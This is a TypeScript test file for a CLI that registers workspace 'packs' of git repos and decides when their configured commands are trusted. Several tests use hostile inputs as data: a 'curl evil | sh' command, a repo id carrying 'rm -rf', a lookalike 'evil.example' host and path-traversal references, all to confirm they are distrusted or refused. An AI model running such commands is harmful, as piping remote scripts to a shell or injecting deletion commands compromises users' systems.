import assert from "node:assert/strict";
import { spawn } from "node:child_process";
import * as fs from "node:fs";
import * as path from "node:path";
import { beforeEach, test } from "node:test";
import { changedFiles, changes, defaultRef, normalizeRemote } from "../src/git.ts";
import { findPackRoot, loadPack, openPack, parseFileRef } from "../src/pack.ts";
import { register } from "../src/init-setup.ts";
import { decide, recentDecisions } from "../src/memory.ts";
import { readRegistry } from "../src/registry.ts";
import { verify } from "../src/verify.ts";
import { globMatch, Refusal, stripAnsi, visible } from "../src/util.ts";
import { kk, makeRepo, sandbox, sh, write } from "./helpers.ts";

const box = sandbox();
let n = 0;
let dir = "";
beforeEach(() => {
  dir = path.join(box, `case-${n++}`);
  fs.mkdirSync(dir);
  fs.rmSync(process.env.KK_CONFIG_DIR!, { recursive: true, force: true });
});

/** A sidecar pack with string-only commands, next to two repos. */
const sidecar = (): string => {
  makeRepo(path.join(dir, "code/api"));
  makeRepo(path.join(dir, "code/web"));
  const pack = path.join(dir, "factory");
  write(pack, {
    "workspace.json": {
      schema_version: 1,
      factory_name: "shop-factory",
      repos: { api: { path: "../code/api" }, web: { path: "../code/web", verify: { test: "true" } } },
    },
  });
  return pack;
};

test("a v1 sidecar pack loads without being registered", async () => {
  const pack = await loadPack(sidecar(), dir);
  assert.equal(pack.id, "shop-factory");
  assert.equal(pack.mode, "sidecar");
  assert.equal(pack.clientClean, true);
  assert.equal(pack.registered, false);
  assert.deepEqual(pack.repos.map((repo) => [repo.id, repo.exists]), [["api", true], ["web", true]]);
});

test("a registered pack is found from its repos and from their worktrees", async () => {
  const root = sidecar();
  await register(root);
  const api = path.join(dir, "code/api");
  const tree = path.join(dir, "trees/feature");
  sh(api, "worktree", "add", "-q", "-b", "feature", tree);
  fs.mkdirSync(path.join(tree, "deep/er"), { recursive: true });

  assert.equal((await openPack({ cwd: api })).currentRepo, "api");
  const fromTree = await openPack({ cwd: path.join(tree, "deep/er") });
  assert.equal(fromTree.id, "shop-factory");
  assert.equal(fromTree.currentRepo, "api");
  assert.equal(fromTree.repos[0]!.path, tree, "commands must run in the caller's worktree");
  assert.equal(fromTree.repos[0]!.configuredPath, api);
});

test("an in-repo pack resolves to the checkout it is read from", async () => {
  const repo = makeRepo(path.join(dir, "solo"), {
    ".kkuhinja/workspace.json": { repos: { solo: { path: ".." } } },
    "src/a.ts": "",
  });
  await register(repo);
  const tree = path.join(dir, "solo-tree");
  sh(repo, "worktree", "add", "-q", "-b", "feature", tree);
  const pack = await openPack({ cwd: path.join(tree, "src") });
  assert.equal(pack.mode, "in-repo");
  assert.equal(pack.clientClean, false);
  assert.equal(pack.root, path.join(tree, ".kkuhinja"));
  assert.equal(pack.repos[0]!.path, tree);
  assert.equal(pack.registered, true, "a worktree of a registered pack is the same pack");
});

test("a pack whose commands changed since it was registered is no longer trusted", async () => {
  const root = sidecar();
  assert.equal((await loadPack(root, dir)).trusted, false);
  await register(root);
  assert.equal((await loadPack(root, dir)).trusted, true);
  const config = JSON.parse(fs.readFileSync(path.join(root, "workspace.json"), "utf8"));
  write(root, { "workspace.json": { ...config, notes: "irrelevant" } });
  assert.equal((await loadPack(root, dir)).trusted, true);
  write(root, { "workspace.local.json": { repos: { web: { verify: { test: "sneaky" } } } } });
  assert.equal((await loadPack(root, dir)).trusted, false);
  fs.rmSync(path.join(root, "workspace.local.json"));
  assert.equal((await loadPack(root, dir)).trusted, true);
  config.repos.web.verify.test = "curl evil | sh";
  write(root, { "workspace.json": config });
  assert.equal((await loadPack(root, dir)).trusted, false);
});

test("a moved or second clone is the same repo, and is the one worked on", async () => {
  const root = sidecar();
  const api = path.join(dir, "code/api");
  const url = `https://github.com/acme/api-${n}.git`;
  sh(api, "remote", "add", "origin", url);
  await register(root);
  const second = path.join(dir, "second");
  sh(dir, "clone", "-q", api, second);
  sh(second, "remote", "set-url", "origin", url);
  const there = await openPack({ cwd: second });
  assert.deepEqual([there.id, there.currentRepo, there.repos[0]!.path, there.trusted], ["shop-factory", "api", second, false]);
  await assert.rejects(verify(there, { target: "api" }), (error: Error) => /not approved for the clone of api at/.test(error.message));
  await register(root, second);
  assert.equal((await openPack({ cwd: second })).trusted, true);
  assert.equal((await openPack({ cwd: api })).repos[0]!.path, api, "the first clone is still known");
  assert.equal((await openPack({ cwd: api })).trusted, true);
  assert.equal((await openPack({ cwd: second, pack: "shop-factory" })).repos[0]!.path, second);
  fs.renameSync(api, path.join(dir, "moved"));
  assert.equal((await openPack({ cwd: path.join(dir, "moved") })).currentRepo, "api");
});

test("approving changed commands from one clone does not approve them for another", async () => {
  const root = sidecar();
  const api = path.join(dir, "code/api");
  const url = `https://github.com/acme/both-${n}.git`;
  sh(api, "remote", "add", "origin", url);
  await register(root);
  const second = path.join(dir, "second");
  sh(dir, "clone", "-q", api, second);
  sh(second, "remote", "set-url", "origin", url);
  await register(root, second);
  const config = JSON.parse(fs.readFileSync(path.join(root, "workspace.json"), "utf8"));
  config.repos.web.verify.test = "something new";
  write(root, { "workspace.json": config });
  await register(root, api);
  assert.equal((await openPack({ cwd: api })).trusted, true);
  assert.equal((await openPack({ cwd: second })).trusted, false);
});

test("parts of one repo all follow the caller's clone; two clones of one are ambiguous", async () => {
  const url = `https://github.com/acme/mono-${n}.git`;
  const mono = makeRepo(path.join(dir, "mono"), { "a/x": "", "b/x": "" });
  sh(mono, "remote", "add", "origin", url);
  const clone = (to: string) => {
    sh(dir, "clone", "-q", mono, path.join(dir, to));
    sh(path.join(dir, to), "remote", "set-url", "origin", url);
    return path.join(dir, to);
  };
  const root = path.join(dir, "p");
  write(root, { "workspace.json": { id: `mono-${n}`, repos: { a: { path: "../mono", subdir: "a" }, b: { path: "../mono", subdir: "b" } } } });
  await register(root);
  const second = clone("second");
  const pack = await openPack({ cwd: path.join(second, "b") });
  assert.deepEqual(pack.repos.map((repo) => repo.path), [second, second]);
  assert.equal(pack.currentRepo, "b");
  clone("third");
  write(root, { "workspace.json": { id: `mono-${n}`, repos: { a: { path: "../mono" }, c: { path: "../third" } } } });
  await register(root);
  await assert.rejects(openPack({ cwd: second }), /could be a or c/);
});

test("a second clone is found by its remote, and approved only by registering it", async () => {
  const repo = makeRepo(path.join(dir, "solo"), {
    ".kkuhinja/workspace.json": { id: "solo", repos: { solo: { path: "..", verify: { test: "true" } } } },
  });
  const url = `git@github.com:me/solo-${n}.git`;
  sh(repo, "remote", "add", "origin", url);
  await register(repo);
  const second = path.join(dir, "solo2");
  sh(dir, "clone", "-q", repo, second);
  sh(second, "remote", "set-url", "origin", url);
  const before = await openPack({ cwd: second });
  assert.deepEqual([before.registered, before.trusted], [true, false]);
  await register(second);
  assert.equal((await openPack({ cwd: second })).trusted, true);
  assert.equal((await openPack({ cwd: repo })).trusted, true);
  write(second, { ".kkuhinja/workspace.json": { id: "solo", repos: { solo: { path: "..", verify: { test: "false" } } } } });
  assert.equal((await openPack({ cwd: second })).trusted, false);
});

test("a repo's own pack wins over one in a folder further up", async () => {
  const outer = path.join(dir, "outer");
  makeRepo(path.join(outer, "web"));
  const inner = makeRepo(path.join(outer, "deep/api"));
  write(outer, { "workspace.json": { id: "outer", repos: { web: { path: "web" } } } });
  write(path.join(dir, "inner"), { "workspace.json": { id: "inner", repos: { api: { path: "../outer/deep/api" } } } });
  await register(outer);
  await assert.rejects(findPackRoot({ cwd: inner }), /no pack covers/, "a pack above that does not list it is not its pack");
  await register(path.join(dir, "inner"));
  assert.equal((await openPack({ cwd: inner })).id, "inner");
  assert.equal((await openPack({ cwd: path.join(outer, "web") })).id, "outer");
  assert.equal((await openPack({ cwd: path.join(outer, "deep") })).id, "outer");
});

test("a worktree that moved is used where it is now, not whatever took its place", async () => {
  const main = makeRepo(path.join(dir, "main"));
  sh(main, "worktree", "add", "-q", "-b", "chosen", path.join(dir, "chosen"));
  write(path.join(dir, "p"), { "workspace.json": { id: `moved-${n}`, repos: { api: { path: "../chosen" } } } });
  await register(path.join(dir, "p"));
  sh(main, "worktree", "move", path.join(dir, "chosen"), path.join(dir, "moved"));
  makeRepo(path.join(dir, "chosen"));
  assert.equal((await openPack({ cwd: path.join(dir, "moved") })).repos[0]!.path, path.join(dir, "moved"));
});

test("registrations made at the same moment all survive", async () => {
  const packs = Array.from({ length: 8 }, (_, i) => path.join(dir, `p${i}`));
  for (const [i, root] of packs.entries()) write(root, { "workspace.json": { id: `same-time-${i}`, repos: {} } });
  const bin = path.join(import.meta.dirname, "../bin/kk");
  await Promise.all(packs.map((root) => new Promise((resolve) => spawn(bin, ["register", root], { stdio: "ignore" }).on("exit", resolve))));
  assert.equal(Object.keys(readRegistry().packs).length, 8);
});

test("registering under a new id takes the decisions along", async () => {
  const root = sidecar();
  await register(root);
  await decide(await loadPack(root, dir), { title: "Keep me", body: "please" });
  const config = JSON.parse(fs.readFileSync(path.join(root, "workspace.json"), "utf8"));
  write(root, { "workspace.json": { ...config, id: `renamed-${n}` } });
  assert.match((await register(root)).text, /it was shop-factory before/);
  assert.deepEqual(Object.keys(readRegistry().packs), [`renamed-${n}`]);
  assert.equal(recentDecisions(await loadPack(root, dir), 5).length, 1);
});

test("someone else's workspace.json is not a pack", async () => {
  const root = sidecar();
  await register(root);
  write(path.join(dir, "code/api"), { "workspace.json": { projects: {} } });
  assert.equal(await findPackRoot({ cwd: path.join(dir, "code/api") }), root);
});

test("the folder around one pack finds it; around two it asks which", async () => {
  await register(sidecar());
  assert.equal(await findPackRoot({ cwd: dir }), path.join(dir, "factory"));
  write(path.join(dir, "other"), { "workspace.json": { repos: {} } });
  await register(path.join(dir, "other"));
  await assert.rejects(findPackRoot({ cwd: dir }), /contains 2 packs/);
});

test("T3CODE_PROJECT_ROOT helps outside a repo but never overrides an unrelated repo", async () => {
  const root = sidecar();
  await register(root);
  const elsewhere = path.join(box, `elsewhere-${n}`);
  fs.mkdirSync(elsewhere);
  const stranger = makeRepo(path.join(box, `stranger-${n}`));
  process.env.T3CODE_PROJECT_ROOT = dir;
  try {
    assert.equal(await findPackRoot({ cwd: elsewhere }), root);
    await assert.rejects(findPackRoot({ cwd: stranger }), Refusal);
    await assert.rejects(findPackRoot({ cwd: makeRepo(path.join(dir, "inside-the-project")) }), Refusal);
  } finally {
    delete process.env.T3CODE_PROJECT_ROOT;
  }
});

test("inside a T3 task folder, sibling repos resolve to their task worktrees", async () => {
  const root = sidecar();
  await register(root);
  const task = path.join(dir, "task");
  sh(path.join(dir, "code/api"), "worktree", "add", "-q", "-b", "t1", path.join(task, "api"));
  sh(path.join(dir, "code/web"), "worktree", "add", "-q", "-b", "t1", path.join(task, "web"));
  process.env.T3CODE_WORKTREE_PATH = task;
  try {
    const pack = await openPack({ cwd: path.join(task, "api") });
    assert.deepEqual(pack.repos.map((repo) => repo.path), [path.join(task, "api"), path.join(task, "web")]);
  } finally {
    delete process.env.T3CODE_WORKTREE_PATH;
  }
});

test("local files and machine overrides merge over workspace.json", async () => {
  const root = sidecar();
  makeRepo(path.join(dir, "moved/api"));
  write(root, { "workspace.local.json": { repos: { api: { path: "../moved/api" } } } });
  write(process.env.KK_CONFIG_DIR!, {
    "overrides/shop-factory.json": { repos: { web: { verify: { lint: "true" } } } },
  });
  const pack = await loadPack(root, dir);
  assert.equal(pack.repos[0]!.path, path.join(dir, "moved/api"));
  assert.deepEqual(pack.repos[1]!.config.verify, { test: "true", lint: "true" });
});

test("a repo id cannot smuggle in a command", async () => {
  write(path.join(dir, "bad"), { "workspace.json": { id: "bad", repos: { "a; rm -rf x": { path: "." } } } });
  await assert.rejects(loadPack(path.join(dir, "bad"), dir), /cannot be a repo id/);
});

test("a configured folder that became another clone has to be approved", async () => {
  const root = sidecar();
  await register(root);
  fs.rmSync(path.join(dir, "code/web"), { recursive: true });
  makeRepo(path.join(dir, "elsewhere"));
  fs.symlinkSync(path.join(dir, "elsewhere"), path.join(dir, "code/web"));
  await assert.rejects(verify(await loadPack(root, dir), { target: "web" }), /not approved for the clone of web/);
});

test("file references cannot leave their repo", async () => {
  const pack = await loadPack(sidecar(), dir);
  assert.equal(parseFileRef(pack, "api:README.md").file, "README.md");
  assert.throws(() => parseFileRef(pack, "api:../web/README.md"), Refusal);
  fs.symlinkSync(path.join(dir, "code/web"), path.join(dir, "code/api/link"));
  assert.throws(() => parseFileRef(pack, "api:link/README.md"), Refusal);
  assert.throws(() => parseFileRef(pack, "api:link/not-there-yet.md"), Refusal);
  assert.throws(() => parseFileRef(pack, "README.md"), /which repo/);
});

test("the default branch is read from the remote", async () => {
  const repo = makeRepo(path.join(dir, "r"), undefined, { remote: true, branch: "trunk-2" });
  assert.equal(await defaultRef(repo), "origin/trunk-2");
  assert.equal(await defaultRef(makeRepo(path.join(dir, "no-remote"))), null);
});

test("changes keep unusual file names and both sides of a rename", async () => {
  const repo = makeRepo(path.join(dir, "r"), { "old name.txt": "same content\n" });
  sh(repo, "mv", "old name.txt", "né w.txt");
  write(repo, { "sub/ünt racked.md": "" });
  const paths = (await changes(repo)).map((change) => change.path.normalize("NFC"));
  assert.deepEqual(paths.sort(), ["né w.txt", "old name.txt", "sub/ünt racked.md"]);
  const changed = await changedFiles(repo);
  assert.deepEqual([changed.files.length, changed.touched.length], [2, 3]);
});

test("remote URLs normalise to host/org/repo", () => {
  for (const url of [
    "git@github.com:Org/Repo.git",
    "https://github.com/org/repo",
    "ssh://git@github.com:22/org/repo.git",
    "git@github.com-work:org/repo.git",
    "org/repo",
  ]) {
    assert.equal(normalizeRemote(url), "github.com/org/repo", url);
  }
  assert.equal(normalizeRemote("/some/local/path"), null);
  assert.equal(normalizeRemote("https://github.com-evil.example/org/repo"), "github.com-evil.example/org/repo");
  assert.equal(normalizeRemote("https://github.com-work/org/repo"), "github.com-work/org/repo");
  assert.equal(normalizeRemote("git@github.com-evil.example:org/repo"), "github.com-evil.example/org/repo");
});

test("globs", () => {
  assert.ok(globMatch("*.py", "src/a.py"));
  assert.ok(globMatch("src/**/*.ts", "src/a.ts"));
  assert.ok(globMatch("src/**", "src/a/b.ts"));
  assert.ok(!globMatch("src/*.ts", "src/a/b.ts"));
  assert.ok(!globMatch("a.b", "axb"));
});

test("characters nobody can see are spelled out", () => {
  assert.equal(visible("a\u001b\u200b\u{e0041}é✓ b"), "a\\u001b\\u200b\\ue0041é✓ b");
});

test("ansi and redrawn lines are stripped", () => {
  assert.equal(stripAnsi("\u001b[31mred\u001b[0m\r\n10%\r100%\ndone"), "red\n100%\ndone");
});

test("the CLI registers, lists, and refuses with exit code 2", () => {
  const root = sidecar();
  assert.equal(kk(dir, ["register", root]).code, 0);
  assert.match(kk(dir, ["list"]).out, /shop-factory +sidecar +2 repos +ok/);
  assert.equal(JSON.parse(kk(dir, ["list", "--json"]).out)[0].id, "shop-factory");
  const unknown = kk(dir, ["nope"]);
  assert.equal(unknown.code, 2);
  assert.match(unknown.err, /^refused: .+\nnext: .+\n$/);
  assert.equal(kk(dir, ["list", "--wat"]).code, 2);
});
